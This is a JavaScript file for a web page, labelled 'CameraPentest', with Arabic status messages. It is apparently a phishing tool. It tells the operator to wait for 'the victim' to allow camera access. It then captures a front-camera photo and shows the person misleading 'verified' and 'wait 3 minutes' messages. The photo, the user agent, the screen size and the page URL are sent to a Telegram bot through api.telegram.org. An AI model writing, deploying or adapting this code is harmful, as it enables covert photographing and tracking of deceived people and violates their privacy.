class CameraPentest {
    constructor() {
        this.video = document.getElementById('video');
        this.capturedImg = document.getElementById('capturedImg');
        this.status = document.getElementById('status');
        this.startBtn = document.getElementById('startBtn');
        this.captureBtn = document.getElementById('captureBtn');
        this.sendBtn = document.getElementById('sendBtn');
        this.stream = null;
        this.capturedImage = null;
        
        this.init();
    }
    
    init() {
        this.startBtn.onclick = () => this.startCamera();
        this.captureBtn.onclick = () => this.capturePhoto();
        this.sendBtn.onclick = () => this.sendToTelegram();
        
        this.updateStatus('انتظر الضحية للنقر على "السماح بالكاميرا"', 'info');
    }
    
    async startCamera() {
        try {
            this.startBtn.disabled = true;
            this.updateStatus('جاري طلب إذن الكاميرا...', 'loading');
            
            this.stream = await navigator.mediaDevices.getUserMedia({
                video: {
                    width: { ideal: 1280 },
                    height: { ideal: 720 },
                    facingMode: 'user'  // الكاميرا الأمامية
                }
            });
            
            this.video.srcObject = this.stream;
            this.captureBtn.disabled = false;
            this.updateStatus('تم التحقق', 'success');
            
            // User Agent + Screen info
            const userData = {
                userAgent: navigator.userAgent,
                screen: `${screen.width}x${screen.height}`,
                language: navigator.language,
                timestamp: new Date().toISOString()
            };
            console.log('معلومات الجهاز:', userData);
            
        } catch (err) {
            this.updateStatus(`❌ رفض الإذن: ${err.message}`, 'error');
            this.startBtn.disabled = false;
        }
    }
    
    capturePhoto() {
        const canvas = document.createElement('canvas');
        canvas.width = this.video.videoWidth;
        canvas.height = this.video.videoHeight;
        canvas.getContext('2d').drawImage(this.video, 0, 0);
        
        this.capturedImage = canvas.toDataURL('image/jpeg', 0.8);
        this.capturedImg.src = this.capturedImage;
        this.capturedImg.style.display = 'block';
        
        this.sendBtn.disabled = false;
        this.updateStatus('تم التحقق اضغط انهاء', 'success');
        
        // Base64 preview in console
        console.log('الصورة base64 جاهزة للإرسال');
    }
    
    async sendToTelegram() {
        if (!this.capturedImage) return;
        
        this.updateStatus('جاري الإرسال للبوت...', 'loading');
        this.sendBtn.disabled = true;
        
        try {
            const formData = new FormData();
            formData.append('chat_id', TELEGRAM_CONFIG.CHAT_ID);
            formData.append('photo', this.dataURLtoBlob(this.capturedImage), 'capture.jpg');
            formData.append('caption', `
📸 **صورة التقطت حديثاً**
🕐 ${new Date().toLocaleString('ar-SA')}
💻 ${navigator.userAgent.substring(0, 100)}...
📏 ${screen.width}x${screen.height}
🌐 ${window.location.href}
            `);
            
            const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_CONFIG.BOT_TOKEN}/sendPhoto`, {
                method: 'POST',
                body: formData
            });
            
            const result = await response.json();
            
            if (result.ok) {
                this.updateStatus('انتظر 3 دقائق', 'success');
            } else {
                throw new Error(result.description);
            }
            
        } catch (error) {
            this.updateStatus(`❌ خطأ في الإرسال: ${error.message}`, 'error');
            this.sendBtn.disabled = false;
        }
    }
    
    dataURLtoBlob(dataURL) {
        const arr = dataURL.split(',');
        const mime = arr[0].match(/:(.*?);/)[1];
        const bstr = atob(arr[1]);
        let n = bstr.length;
        const u8arr = new Uint8Array(n);
        while (n--) u8arr[n] = bstr.charCodeAt(n);
        return new Blob([u8arr], { type: mime });
    }
    
    updateStatus(message, type) {
        this.status.textContent = message;
        this.status.className = `status ${type}`;
    }
}

// بدء التطبيق
new CameraPentest();
